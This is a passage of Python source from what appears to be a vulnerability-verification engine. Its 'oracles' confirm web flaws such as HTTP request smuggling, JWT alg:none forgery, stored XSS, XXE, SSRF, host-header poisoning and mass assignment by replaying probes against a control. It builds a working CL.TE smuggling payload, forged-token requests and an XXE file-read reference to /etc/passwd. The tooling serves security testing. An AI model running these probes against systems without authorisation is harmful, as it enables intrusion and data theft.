_MASKED_VALUE = re.compile(r"\*{2}|\u2022|redacted|x{4,}|required|m(?:in|ax)[:=]", re.I)
# Words API docs, forms and translations put where the value would go.
_PLACEHOLDER_VALUES = frozenset(("string", "text", "password", "hidden", "required", "optional", "true", "false", "null", "none", "secret", "token"))
# Where an object under a secret's name keeps the secret itself: {"password": {"bcrypt": ...}}.
_SECRET_PARTS = frozenset(("hash", "bcrypt", "argon2", "scrypt", "digest", "value", "number"))


def _names_someone(record: dict[str, Any]) -> bool:
    filled = {k.lower() for k, v in record.items() if isinstance(k, str) and v and not isinstance(v, (bool, dict, list))}
    return bool(filled & _IDENTITY_KEYS) or any(isinstance(v, str) and _EMAIL_VALUE.fullmatch(v.strip()) for v in record.values())


def _is_secret_value(key: str, value: Any, *, owned: bool, user_record: bool) -> bool:
    """Whether ``value`` is the secret itself, not a setting, label, link or mask."""
    if isinstance(value, bool) or not isinstance(value, (str, int)):
        return False
    text = str(value).strip()
    if not text or _MASKED_VALUE.search(text):
        return False
    if key in _CARD_KEYS:
        return sum(c.isdigit() for c in text) >= _CARD_KEYS[key]
    if not isinstance(value, str) or text.lower() in _PLACEHOLDER_VALUES or re.search(r"\s", text) or text.startswith(("/", "http://", "https://")):
        return False
    if key in _TOKEN_KEYS and not owned:
        return False
    # In a user record any word may be the password. Elsewhere it has to look
    # generated, or a translation of the word "password" would count.
    return user_record or (len(text) >= 8 and any(c.isdigit() for c in text))


def _sensitive_leaks(data: Any) -> set[tuple[str, str]]:
    """Every (field, value) in the parsed JSON that is a secret or PII value.

    A field name alone is not a leak: login options, translations and API
    descriptions all have a ``password`` key with something truthy behind it.
    """
    if isinstance(data, dict) and any(str(data.get(key, ""))[:1].isdigit() for key in ("openapi", "swagger")):
        return set()  # an API description names its version there; a settings dump may have a "swagger" block
    leaks: set[tuple[str, str]] = set()
    # (node, whether the object around it names someone, whether it is a list entry)
    stack: list[tuple[Any, bool, bool]] = [(data, False, False)]
    while stack:
        cur, parent_named, listed = stack.pop()
        if isinstance(cur, list):
            stack.extend((item, parent_named, True) for item in cur)
        if not isinstance(cur, dict):
            continue
        named = _names_someone(cur)
        owned = named or parent_named or any(_names_someone(v) for v in cur.values() if isinstance(v, dict))
        user_record = named and (listed or bool(cur.get("id") or cur.get("_id")))
        for key, value in cur.items():
            if isinstance(key, str) and key.lower() in _SENSITIVE_KEYS:
                if _is_secret_value(key.lower(), value, owned=owned, user_record=user_record):
                    leaks.add((key.lower(), str(value)))
                elif named or parent_named:
                    parts = [v for k, v in value.items() if k.lower() in _SECRET_PARTS] if isinstance(value, dict) else value if isinstance(value, list) else []
                    leaks.update((key.lower(), str(part)) for part in parts if _is_secret_value(key.lower(), part, owned=True, user_record=False))
            if isinstance(value, (dict, list)):
                stack.append((value, named, False))
    return leaks


def _parse_json_or_jsonp(body: str) -> Any:
    """The JSON document in ``body``, unwrapped from a JSONP callback if it has one."""
    try:
        return json.loads(body)
    except (ValueError, TypeError):
        pass
    text = (body or "").strip()
    call = re.match(r"(?:/\*.{0,200}?\*/)?[^({\[]{0,200}?[\w$.]{1,100}\(", text, re.S)
    if not call:
        return None
    argument, _, rest = text[call.end() :].rpartition(")")
    try:
        return json.loads(argument) if rest.strip() in ("", ";") else None
    except ValueError:
        return None


def _data_exposure_diff(passed: bool, successes: int, attempts: int) -> str:
    if passed:
        return (
            "data_exposure: an unauthenticated GET returned 200 with a sensitive "
            f"field (password/token/ssn/creditCard/...) carrying a value ({successes}/"
            f"{attempts}); secret or PII data is exposed without authentication"
        )
    return (
        "data_exposure: no sensitive field with a lasting value was returned to an unauthenticated "
        f"caller ({successes}/{attempts}); abstain, not a refutation"
    )


def _build_data_exposure_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Sensitive-data-exposure oracle: an UNAUTHENTICATED request returns secret/PII.

    Re-fetches the endpoint with NO Authorization header and confirms HTTP 200 plus
    a JSON body carrying a sensitive field (passwordHash, creditCard, ssn, token,
    ...) with a real value, the same one N/N. Keying off sensitive fields rather
    than "returned 200 + JSON" keeps a legitimately public API (price, quantity,
    ...) from earning a verdict, and a value made up for each request is nobody's
    secret. Read-only, so no safe-mode penalty.
    """
    from engine.probes.primitives import http_get
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or finding.get("target") or "").strip()
    if not url.startswith("http"):
        return None
    seen_every_time: set[tuple[str, str]] | None = None

    async def attempt() -> bool:
        nonlocal seen_every_time
        # A jarless session, deliberately not the shared one. The orchestrator
        # verifies every finding on one ClientSession, and the stored-XSS,
        # stored-SSTI, XXE, type-confusion, mass-assignment and sequential-IDOR
        # oracles all call acquire_test_auth() on it, which leaves a session
        # cookie in the jar. aiohttp then attaches that cookie here, so clearing
        # headers is not enough: this receipt would claim "unauthenticated"
        # about an authenticated read. Bare-IP targets were safe only by
        # accident, because aiohttp does not store cookies for IP hosts.
        # Carry pacing, strict_scope and evidence capture across; only the
        # cookie jar is being isolated. Handing extras to the factory rather
        # than assigning afterwards keeps build_extras in the loop, so the
        # shared pacing state is guaranteed present even if the parent session
        # was built without it.
        async with _anonymous_client(session) as clean:
            status, _, body = await http_get(clean, url, headers={})
        if status != 200 or not body:
            return False
        leaks = _sensitive_leaks(_parse_json_or_jsonp(body))
        seen_every_time = leaks if seen_every_time is None else seen_every_time & leaks
        return bool(seen_every_time)

    return IdempotentReplayOracle.for_intensity(attempt, intensity, diff_builder=_data_exposure_diff)


def _is_shell_or_empty(body: str) -> bool:
    if not body:
        return True
    stripped = body.lstrip().lower()
    return bool(stripped.startswith("<") and len(body) <= 800)


def _trusted_header_diff(passed: bool, successes: int, attempts: int) -> str:
    """Honest evidence wording for the trusted-header-bypass oracle, both branches.

    The proof is the WITH-header-vs-WITHOUT-header differential: the gated path
    returns privileged access (2xx, non-shell body) WITH the spoofed header and a
    denial (401/403) WITHOUT it. A path that returns 200 to both is not gated, so
    the oracle abstains rather than earn a false positive.
    """
    if passed:
        return (
            "trusted_header_bypass: gated path returned privileged access (2xx, "
            "non-shell body) WITH the spoofed header and a denial (401/403) "
            f"WITHOUT it ({successes}/{attempts}); the backend trusts a "
            "client-settable header for authorization"
        )
    return (
        "trusted_header_bypass: the WITH-header-vs-WITHOUT-header differential did "
        f"not hold (privileged-with / denied-without) ({successes}/{attempts}); "
        "abstain, not a refutation"
    )


def _build_trusted_header_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Trusted-header-bypass oracle (WITH-vs-WITHOUT differential).

    Re-sends the gated path WITH the bypass header and confirms privileged access
    (2xx, non-shell body), then re-sends WITHOUT it and confirms denial (401/403),
    N/N. The proof is the differential, never the original finding: a path that
    returns 200 to BOTH is not actually gated, so the oracle abstains rather than
    earn a false positive. Read-only GETs.
    """
    from engine.probes.primitives import http_get
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or "").strip()
    header_name = (recipe or {}).get("header_name")
    header_value = (recipe or {}).get("header_value")
    if not url.startswith("http") or not header_name or not header_value:
        return None

    async def attempt() -> bool:
        # An earlier oracle may have signed in on the shared session, and its cookie opens the path without the header.
        async with _anonymous_client(session) as clean:
            wstatus, _, wbody = await http_get(clean, url, headers={header_name: header_value})
            cstatus, _, _ = await http_get(clean, url, headers={})
        return 200 <= wstatus < 300 and not _is_shell_or_empty(wbody) and cstatus in (401, 403)

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.differential,
        diff_builder=_trusted_header_diff,
    )


def _make_desync_diff(token: str):
    def _desync_diff(passed: bool, successes: int, attempts: int) -> str:
        if passed:
            return f"http_desync: back-end processed a smuggled request (unique token {token} round-tripped) {successes}/{attempts}"
        return f"http_desync: smuggled token {token} did not round-trip ({successes}/{attempts}); abstain"

    return _desync_diff


def _build_http_desync_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """HTTP request-smuggling oracle (CL.TE), response-differential.

    Constructs the CL.TE payload at verify time from the unique token (it is NOT a
    static string), sends it over a RAW asyncio socket, and PASSES iff the marker
    ``DESYNC-SMUGGLED:<token>`` round-trips in the response, N/N. A verified
    verdict comes only from the back-end reproducing the smuggled-request effect
    (the token round-tripping), never from an assertion; a target that does not
    desync never returns the token, so the oracle abstains.

    Scope is http only: a desync over TLS would need a wrapped connection, so an
    https url is rejected rather than silently spoken cleartext to the wrong port.
    """
    from urllib.parse import urlsplit

    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or "").strip()
    token = (recipe or {}).get("token")
    if not url.startswith("http") or not token:
        return None
    parts = urlsplit(url)
    if parts.scheme != "http":
        return None
    host = parts.hostname
    port = parts.port or 80
    if not host:
        return None
    token = str(token)
    smuggled_path = (recipe or {}).get("smuggled_path", "/smuggled")
    marker = b"DESYNC-SMUGGLED:" + token.encode()

    # The smuggled request carries the target's own Host so the desync survives a
    # real vhosted back-end (a mismatched Host can suppress it); the outer request
    # is addressed to the same host. Against the in-process lab the Host is ignored
    # (it keys only off the smuggled request-line token), so these are correct
    # there too.
    smuggled = f"GET {smuggled_path}?token={token} HTTP/1.1\r\nHost: {host}\r\n\r\n"
    body = "0\r\n\r\n" + smuggled
    # Content-Length must count BYTES, not str chars: a multibyte token would make
    # len(str) < len(utf-8), declaring a short body that truncates the smuggled
    # block. Derive the declared length from the final encoded bytes.
    body_bytes = body.encode()
    head = f"POST / HTTP/1.1\r\nHost: {host}\r\nContent-Length: {len(body_bytes)}\r\nTransfer-Encoding: chunked\r\n\r\n"
    payload = head.encode() + body_bytes
    max_response_bytes = 64 * 1024

    async def attempt() -> bool:
        if not await _may_send(session, url):
            return False
        try:
            # Raw asyncio.open_connection, NOT aiohttp: aiohttp normalizes and
            # forbids a request carrying both Content-Length and a conflicting
            # Transfer-Encoding, so it cannot express the CL.TE desync at all.
            reader, writer = await asyncio.wait_for(asyncio.open_connection(host, port), timeout=5.0)
        except (asyncio.TimeoutError, ConnectionError, OSError):
            return False
        try:
            writer.write(payload)
            await writer.drain()
            buf = b""
            while len(buf) < max_response_bytes:
                try:
                    data = await asyncio.wait_for(reader.read(4096), timeout=5.0)
                except asyncio.TimeoutError:
                    break
                if not data:
                    break
                buf += data
                if marker in buf:
                    break
            return marker in buf
        except (asyncio.TimeoutError, ConnectionError, OSError):
            return False
        finally:
            writer.close()
            with contextlib.suppress(ConnectionError, OSError):
                await writer.wait_closed()

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.server_state,
        diff_builder=_make_desync_diff(token),
    )


def _jwt_alg_none_diff(passed: bool, successes: int, attempts: int) -> str:
    """Honest evidence wording for the JWT alg:none oracle, both branches.

    The proof is the forged-vs-bogus-signature differential: the gated endpoint
    grants privileged access (2xx, non-shell body) for the unsigned (alg:none)
    token and denies (401/403) a token with a bogus HS256 signature. An endpoint
    that grants both is unauthenticated and one that denies the unsigned token is
    not vulnerable, so neither earns a verdict.
    """
    if passed:
        return (
            "jwt_alg_none: endpoint granted privileged access (2xx, non-shell "
            "body) for an UNSIGNED alg:none token but denied (401/403) a token "
            f"with a bogus HS256 signature ({successes}/{attempts}); the server "
            "honors alg:none from the token header"
        )
    return (
        "jwt_alg_none: the forged-vs-bogus-signature differential did not hold "
        f"(accepted-unsigned / rejected-bogus) ({successes}/{attempts}); abstain, "
        "not a refutation"
    )


# A control token that is structurally a real HS256 JWT but signed with the
# wrong key, so a server that validates signatures rejects it (401/403). It must
# NOT be alg:none: its only job is to prove the endpoint enforces SOME signature
# check, isolating the alg:none acceptance as the bug rather than open auth.
_BOGUS_SIG_TOKEN = ".".join(
    (
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9",
        "eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9",
        "ptai0000bogussignature0000notvalid0000xx",
    )
)


def _build_jwt_alg_none_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """JWT alg:none oracle (forged-vs-bogus-signature differential).

    Re-sends the protected endpoint WITH the probe's forged unsigned (alg:none)
    token and confirms privileged access (2xx, non-shell body), then re-sends WITH
    a token carrying a bogus HS256 signature and confirms rejection (401/403),
    N/N. The proof is the differential, never the original finding: an endpoint
    that grants 200 to BOTH is unauthenticated, and one that rejects the unsigned
    token is not vulnerable, so the oracle abstains rather than earn a false
    positive. Read-only GETs.
    """
    from engine.probes.primitives import http_get
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or finding.get("target") or "").strip()
    forged_token = (recipe or {}).get("forged_token")
    if not url.startswith("http") or not forged_token:
        return None

    async def attempt() -> bool:
        # Without the cookie an earlier oracle's account left on the shared session.
        async with _anonymous_client(session) as clean:
            fstatus, _, fbody = await http_get(clean, url, headers={"Authorization": f"Bearer {forged_token}"})
            bstatus, _, _ = await http_get(clean, url, headers={"Authorization": f"Bearer {_BOGUS_SIG_TOKEN}"})
        return 200 <= fstatus < 300 and not _is_shell_or_empty(fbody) and bstatus in (401, 403)

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.differential,
        diff_builder=_jwt_alg_none_diff,
    )


def _stored_xss_diff(passed: bool, successes: int, attempts: int) -> str:
    """Honest evidence wording for the stored-XSS oracle, both branches.

    The proof is that the raw canary (literal "<ptaiSX9173>") survived UNESCAPED
    on read-back: the input was stored AND rendered without HTML-encoding. A page
    that escapes output returns &lt;ptaiSX9173&gt;, so the raw canary never
    survives and the escaped twin makes the oracle abstain rather than earn a
    false verdict.
    """
    if passed:
        return (
            "stored_xss: the raw canary survived UNESCAPED on read-back "
            f"({successes}/{attempts}); input is stored and rendered without "
            "HTML-encoding (stored XSS)"
        )
    return f"stored_xss: the raw canary did not survive unescaped on read-back ({successes}/{attempts}); abstain, not a refutation"


def _stored_xss_canary() -> str:
    """A tag nobody has stored before. The leading raw "<" is the point: if it
    survives verbatim on read the sink stored AND rendered it without
    HTML-encoding. A server that escapes output renders &lt;ptaiSX9173...&gt;
    instead, so the raw form never appears and the oracle abstains. New for every
    attempt: a fixed one would still be on the page from an earlier finding and
    confirm a field that stores nothing."""
    return f"<ptaiSX9173{secrets.token_hex(4)}>"


def _build_stored_xss_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Stored-XSS oracle (POST-then-GET round-trip, escaped-control twin).

    POSTs a unique canary ("<ptaiSX9173...>") to ``store_url[store_param]`` and GETs
    ``read_url``, PASSing iff the RAW canary (with the literal "<") survives
    UNESCAPED in an HTML response, N/N. Surviving raw proves the input was both
    stored and rendered without HTML-encoding. A server that escapes output renders
    the &lt;ptaiSX9173...&gt; control, which never matches the raw canary, so the
    oracle abstains rather than earn a false positive. So does JSON or plain text,
    where a raw "<" is correct and no browser renders it. The canary write reuses
    OracleKind.server_state (a stored, read-back effect), mirroring the probe's
    JSON-then-form POST shapes.
    """
    from engine.probes.primitives import http_get, http_post_form, http_post_json
    from engine.probes.web.stored_xss import renders_as_html
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    store_url = ((recipe or {}).get("store_url") or "").strip()
    read_url = ((recipe or {}).get("read_url") or "").strip()
    store_param = (recipe or {}).get("store_param", "comment")
    if not store_url.startswith("http") or not read_url.startswith("http"):
        return None
    _base = f"{urlsplit(store_url).scheme}://{urlsplit(store_url).netloc}"
    # Posting a comment usually needs a session. One signup sets the session cookie
    # (cookie-auth targets) and returns a bearer header (token-auth targets).
    _headers = _account_headers(session, _base, intensity)

    async def attempt() -> bool:
        headers = await _headers()
        canary = _stored_xss_canary()
        body = {store_param: canary, "rating": 1}
        # Read back after EACH body shape, not on POST status: a server that reads
        # form fields returns 200 to a JSON POST while storing nothing, so trusting
        # the status would stop early with the canary never planted. Only the RAW
        # canary surviving (literal "<ptaiSX9173...>") counts; an escaping page renders
        # &lt;ptaiSX9173...&gt; instead, so the escaped twin makes the oracle abstain.
        for poster in (http_post_form, http_post_json):
            await poster(session, store_url, body, headers=headers)
            rstatus, rheaders, rbody = await http_get(session, read_url, headers=headers)
            if rstatus == 200 and rbody and canary in rbody and renders_as_html(rheaders):
                return True
        return False

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.server_state,
        diff_builder=_stored_xss_diff,
    )


def _host_header_diff(passed: bool, successes: int, attempts: int) -> str:
    """Honest evidence wording for the host-header-poison oracle, both branches.

    The proof is the poisoned-vs-legit differential: the attacker host reflected
    back (in a reset link, body, or response header) WITH the poison override and
    was absent WITH the legitimate host. A target that reflects the poison host
    regardless builds the link from client input unconditionally and fails the
    legit control, so the oracle abstains rather than earn a false positive.
    """
    if passed:
        return (
            "host_header_poison: the attacker host reflected back (reset link / "
            "body / response header) WITH the poison override and was absent WITH "
            f"the legitimate host ({successes}/{attempts}); the link generator "
            "trusts a client-settable host header"
        )
    return (
        "host_header_poison: the poisoned-vs-legit differential did not hold "
        f"(poison-reflected / legit-clean) ({successes}/{attempts}); abstain, "
        "not a refutation"
    )


def _build_host_header_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Host-header-poisoning oracle (poisoned-vs-legit differential).

    Re-sends the reset request WITH the attacker host in the override header
    (Host / X-Forwarded-Host) and confirms the poison host reflects back in the
    response (a reset link, body, or response header value), then re-sends WITH
    the legitimate host and confirms the poison host is absent, N/N. The proof is
    the differential, never the original finding: a target that reflects the
    poison host regardless builds the link from client input unconditionally and
    fails the legit control, so the oracle abstains rather than earn a false
    positive. The host has to come back as the host of a URL: an error page that
    names the unknown host has not built a link from it. Routes through
    http_post_json so strict_scope and rate limits are honored.
    """
    from engine.probes.primitives import http_post_json
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or "").strip()
    poison_host = (recipe or {}).get("poison_host")
    if not url.startswith("http") or not poison_host:
        return None
    header_name = (recipe or {}).get("header_name", "X-Forwarded-Host")
    legit_host = (recipe or {}).get("legit_host") or urlsplit(url).hostname or "localhost"
    body = (recipe or {}).get("body") or {"email": "ptai-canary@ptai-host-canary.example"}

    in_url = re.compile(r"(?://|\\/\\/|%2F%2F)" + re.escape(poison_host) + r"(?![\w.-])", re.I)

    def _reflects(resp_headers: dict[str, str], resp_body: str) -> bool:
        values = [value.strip() for value in (resp_headers or {}).values() if isinstance(value, str)]
        return any(in_url.search(text) for text in [resp_body or "", *values]) or any(value.lower() == poison_host.lower() for value in values)

    async def attempt() -> bool:
        pstatus, phdr, pbody = await http_post_json(session, url, body, headers={header_name: poison_host})
        lstatus, lhdr, lbody = await http_post_json(session, url, body, headers={header_name: legit_host})
        return 200 <= pstatus < 400 and lstatus != 0 and _reflects(phdr, pbody) and poison_host not in f"{lhdr}{lbody}"

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.differential,
        diff_builder=_host_header_diff,
    )


def _xxe_diff(passed: bool, successes: int, attempts: int) -> str:
    """Honest evidence wording for the XXE oracle, both branches.

    The proof is that the disclosed-file marker surfaced for the XXE payload (the
    XML parser resolved an external entity to a host file) and was absent for the
    benign control twin (inert XML, no external entity). A parser that echoes the
    marker regardless surfaces it for the control too, so the twin makes the
    oracle abstain rather than earn a false verdict.
    """
    if passed:
        return (
            "xxe_external_entity: disclosed-file marker surfaced for the XXE "
            f"payload but absent for the benign control twin ({successes}/{attempts}); "
            "the XML parser resolved an external entity to a host file"
        )
    return (
        "xxe_external_entity: marker did not surface for the XXE payload while "
        f"staying absent for the control ({successes}/{attempts}); abstain, not a refutation"
    )


def _build_xxe_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """XXE oracle (external-entity file disclosure, benign-control twin).

    Re-POSTs the XXE XML (carrying an external entity that resolves a host file
    like ``file:///etc/passwd``) and a benign control XML with no external entity,
    and confirms the disclosed-file marker appears ONLY for the XXE payload. A
    parser that resolves the entity discloses the host file for the XXE payload but
    never for the inert control, so a stable asymmetry is proof the parser
    dereferences external entities. A page that echoes the marker regardless
    surfaces it for the control too, so the twin makes the oracle abstain rather
    than earn a false verdict.

    Mirrors the web.xxe_upload probe: it POSTs raw application/xml via the probe's
    own ``_post_xml`` (shape="raw"), so detection can't drift from the attack. The
    import/upload endpoint can sit behind auth, so it acquires a session first
    (mirroring the stored-XSS oracle). Read-only: malformed XML trips a parse path,
    it does not mutate state, so replaying it is safe in every mode.
    """
    from engine.probes.web.xxe_upload import _post_xml
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or finding.get("target") or "").strip()
    xml_payload = (recipe or {}).get("xml_payload")
    marker = (recipe or {}).get("marker")
    control_payload = (recipe or {}).get("control_payload") or '<?xml version="1.0"?><foo>baseline</foo>'
    if not url.startswith("http") or not xml_payload or not marker:
        return None
    payload_bytes = xml_payload.encode() if isinstance(xml_payload, str) else xml_payload
    control_bytes = control_payload.encode() if isinstance(control_payload, str) else control_payload
    _base = f"{urlsplit(url).scheme}://{urlsplit(url).netloc}"
    _headers = _account_headers(session, _base, intensity)

    async def attempt() -> bool:
        headers = await _headers()
        pstatus, _, pbody, _ = await _post_xml(
            session,
            url,
            payload_bytes,
            shape="raw",
            extra_headers=headers or None,
        )
        cstatus, _, cbody, _ = await _post_xml(
            session,
            url,
            control_bytes,
            shape="raw",
            extra_headers=headers or None,
        )
        # The proof is the marker differential, NOT a 200: require only a real
        # response (_post_xml returns status 0 on a transport error). The benign
        # control twin remains the false-positive guard.
        return pstatus != 0 and cstatus != 0 and (marker in (pbody or "")) and (marker not in (cbody or ""))

    return IdempotentReplayOracle.for_intensity(attempt, intensity, diff_builder=_xxe_diff)


def _ssrf_diff(passed: bool, successes: int, attempts: int) -> str:
    """Honest evidence wording for the SSRF oracle, both branches.

    The proof is the fetched-content differential: the distinctive marker
    surfaced when the server fetched the attacker-chosen probe_url and was absent
    when it fetched the control_url. An endpoint that returns the marker
    regardless (no real server-side fetch) surfaces it for the control too, so the
    differential makes the oracle abstain rather than earn a false verdict.
    """
    if passed:
        return (
            "ssrf_fetched_content: distinctive marker surfaced when the server "
            "fetched the attacker-chosen probe_url but absent when it fetched the "
            f"control_url ({successes}/{attempts}); the server fetched an "
            "attacker-controlled URL and returned its body"
        )
    return f"ssrf_fetched_content: the probe_url-vs-control_url marker differential did not hold ({successes}/{attempts}); abstain, not a refutation"


def _build_ssrf_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """SSRF oracle (non-blind, fetched-content differential).

    Re-issues the fetch endpoint with the URL parameter set to an attacker-chosen
    probe_url whose fetched body carries a distinctive marker, then re-issues it
    with a control_url that cannot yield the marker, and confirms the marker
    appears ONLY for the probe_url, N/N. The marker surfacing proves the server
    fetched an attacker-controlled URL and echoed its body (the non-blind SSRF
    bug). An endpoint that returns the marker regardless surfaces it for the
    control too, so the differential makes the oracle abstain rather than earn a
    false positive. Read-only GETs; builds the attack URL via the probe's own
    _build_attack_url so detection can't drift from the attack.
    """
    from engine.probes.primitives import http_get
    from engine.probes.web.ssrf_cloud_metadata import _build_attack_url
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or finding.get("target") or "").strip()
    param = (recipe or {}).get("param", "url")
    probe_url = (recipe or {}).get("probe_url")
    marker = (recipe or {}).get("marker")
    control_url = (recipe or {}).get("control_url") or "about:blank"
    if not url.startswith("http") or not probe_url or not marker:
        return None
    # An endpoint that repeats the submitted URL ("queued http://...") would show
    # a marker that is part of it without fetching anything.
    if str(marker).lower() in str(probe_url).lower():
        return None

    async def attempt() -> bool:
        pstatus, _, pbody = await http_get(session, _build_attack_url("", url, param, probe_url))
        cstatus, _, cbody = await http_get(session, _build_attack_url("", url, param, control_url))
        return pstatus != 0 and cstatus != 0 and (marker in (pbody or "")) and (marker not in (cbody or ""))

    return IdempotentReplayOracle.for_intensity(attempt, intensity, diff_builder=_ssrf_diff)


def _type_confusion_diff(passed: bool, successes: int, attempts: int) -> str:
    """Honest evidence wording for the type-confusion oracle, both branches.

    The proof is the selective-acceptance differential: the app ACCEPTED the
    type-confused value (e.g. quantity=-5) while REJECTING an obviously-invalid
    junk control (a non-numeric string in the numeric field). An app that
    accepts everything (no validation) accepts the junk too, and one that
    accepts nothing rejects the bad value too, so neither earns a verdict.
    """
    if passed:
        return (
            "type_confusion: the app accepted the type-confused value while "
            f"rejecting an obviously-invalid junk control ({successes}/{attempts}); "
            "value-level validation is missing at the input boundary"
        )
    return f"type_confusion: the accepted-bad / rejected-junk differential did not hold ({successes}/{attempts}); abstain, not a refutation"


# An obviously-invalid value for a numeric field: a non-numeric string no
# correctly-validating numeric endpoint should accept. Its only job is to prove
# the endpoint enforces SOME value check, isolating the type-confused bad_value
# acceptance as the bug rather than an endpoint that accepts everything.
_TYPE_CONFUSION_JUNK = "ptaiJUNKzz"


def _build_type_confusion_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Type-confusion / missing-value-validation oracle (selective-acceptance).

    Re-POSTs the type-confused ``bad_value`` (e.g. quantity=-5) and confirms the
    app ACCEPTS it, then POSTs an obviously-invalid junk control (a non-numeric
    string in the same field) and confirms the app REJECTS it, N/N. The proof is
    the selective-acceptance differential, never the original finding: an app
    that accepts everything (no validation at all) accepts the junk too, and one
    that accepts nothing rejects the bad value too, so either way the oracle
    abstains rather than earn a false positive.

    Acceptance mirrors the web.type_confusion probe's ``_accepted``: a 200/201
    status AND the value taking effect, shown either by the accept_marker
    appearing or the same field coming back with that value. The cart/order
    endpoints sit
    behind auth, so it acquires a session first (mirroring the stored-XSS
    oracle). The bad_value write reuses OracleKind.server_state (a stored,
    read-back effect on the perturbed value being accepted).
    """
    from engine.probes.primitives import http_post_json
    from engine.probes.web.type_confusion import _BASELINE_PAYLOAD, _accepted
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or finding.get("target") or "").strip()
    param = (recipe or {}).get("param", "quantity")
    bad_value = (recipe or {}).get("bad_value")
    if not url.startswith("http") or bad_value is None:
        return None
    marker = (recipe or {}).get("accept_marker")
    _base = f"{urlsplit(url).scheme}://{urlsplit(url).netloc}"
    _headers = _account_headers(session, _base, intensity)

    def _took(status: int, body: str, value: Any) -> bool:
        if marker:
            return status in (200, 201) and marker in (body or "")
        return _accepted(status, body, value, param)

    async def _send(value: Any) -> tuple[int, str]:
        headers = await _headers()
        payload = dict(_BASELINE_PAYLOAD)
        payload[param] = value
        status, _, body = await http_post_json(session, url, payload, headers=headers)
        return status, body

    async def attempt() -> bool:
        bstatus, bbody = await _send(bad_value)
        jstatus, _ = await _send(_TYPE_CONFUSION_JUNK)
        # The control has to be refused. A 200 that does not echo the junk is
        # an endpoint that ignored the field, which proves nothing.
        return _took(bstatus, bbody, bad_value) and 400 <= jstatus < 600

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.server_state,
        diff_builder=_type_confusion_diff,
    )


def _mass_assignment_diff(passed: bool, successes: int, attempts: int) -> str:
    """Honest evidence wording for the mass-assignment oracle, both branches.

    The proof is the before-and-after of one new account's own record: the field did
    not hold the privileged value, one write carrying it was sent, and the re-read
    showed it. An app that strips the field (or pins it server-side) shows the same
    value both times, so the oracle abstains rather than earn a false positive.
    """
    if passed:
        return (
            "mass_assignment: a new account's own record did not hold the privileged "
            "value, and did on re-read after the account sent one write carrying it "
            f"({successes}/{attempts}); the endpoint binds a client-settable privileged attribute"
        )
    return (
        "mass_assignment: a new account's own record did not change to the privileged "
        f"value after a write carrying it ({successes}/{attempts}); abstain, not a refutation"
    )


def _mass_assignment_signup_diff(passed: bool, successes: int, attempts: int) -> str:
    """Same proof for a signup: two registrations that differ only in the field."""
    if passed:
        return (
            "mass_assignment: an account registered with the privileged value held it "
            "when its stored record was read back, and one registered without it did "
            f"not ({successes}/{attempts}); the signup binds a client-settable privileged attribute"
        )
    return (
        "mass_assignment: registering with and without the privileged value did not "
        f"give stored records that differ in it ({successes}/{attempts}); abstain, not a refutation"
    )


def _build_mass_assignment_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Mass-assignment oracle (fresh-principal self-escalation).

    A brand-new account starts non-privileged, so each attempt acquires its OWN
    fresh principal, locates its own record, confirms the privileged field is NOT
    already set, writes the privileged value to its own record, and RE-READS,
    PASSing iff the field flips to the privileged value, N/N. A fresh principal per
    attempt makes the proof meaningful (a regular user escalated ITSELF, not a
    record that was already privileged) and idempotent under replay (each attempt
    mutates its own throwaway record, never a shared one). The verdict is the
    persisted state on re-read, never the write response status. If the field is
    already privileged on a brand-new account, or never flips after the write, the
    oracle abstains. Reuses OracleKind.server_state (a read-back state effect).

    Method "post" is a signup, not an update: there each attempt registers one
    account without the field and one with it, and compares their stored records.
    """
    from engine.probes.auth.runner import auth_headers
    from engine.probes.primitives import http_get, http_patch_json, http_post_json, http_put_json
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    user_template = ((recipe or {}).get("user_template") or "").strip()
    collection_url = ((recipe or {}).get("collection_url") or "").strip()
    field = (recipe or {}).get("field")
    value = (recipe or {}).get("value")
    identity_field = (recipe or {}).get("identity_field") or "email"
    if not user_template.startswith("http") or not collection_url.startswith("http") or not field or value is None:
        return None
    # A route such as /api/users/me has no id. It can be proven when the recipe's
    # collection_url is the caller's own record, which the probe read before.
    own_record = collection_url if urlsplit(collection_url).path.rstrip("/").rsplit("/", 1)[-1] in ("me", "profile", "account", "user") else None
    if "{id}" not in user_template and not own_record:
        return None
    method = str((recipe or {}).get("method", "patch")).lower()
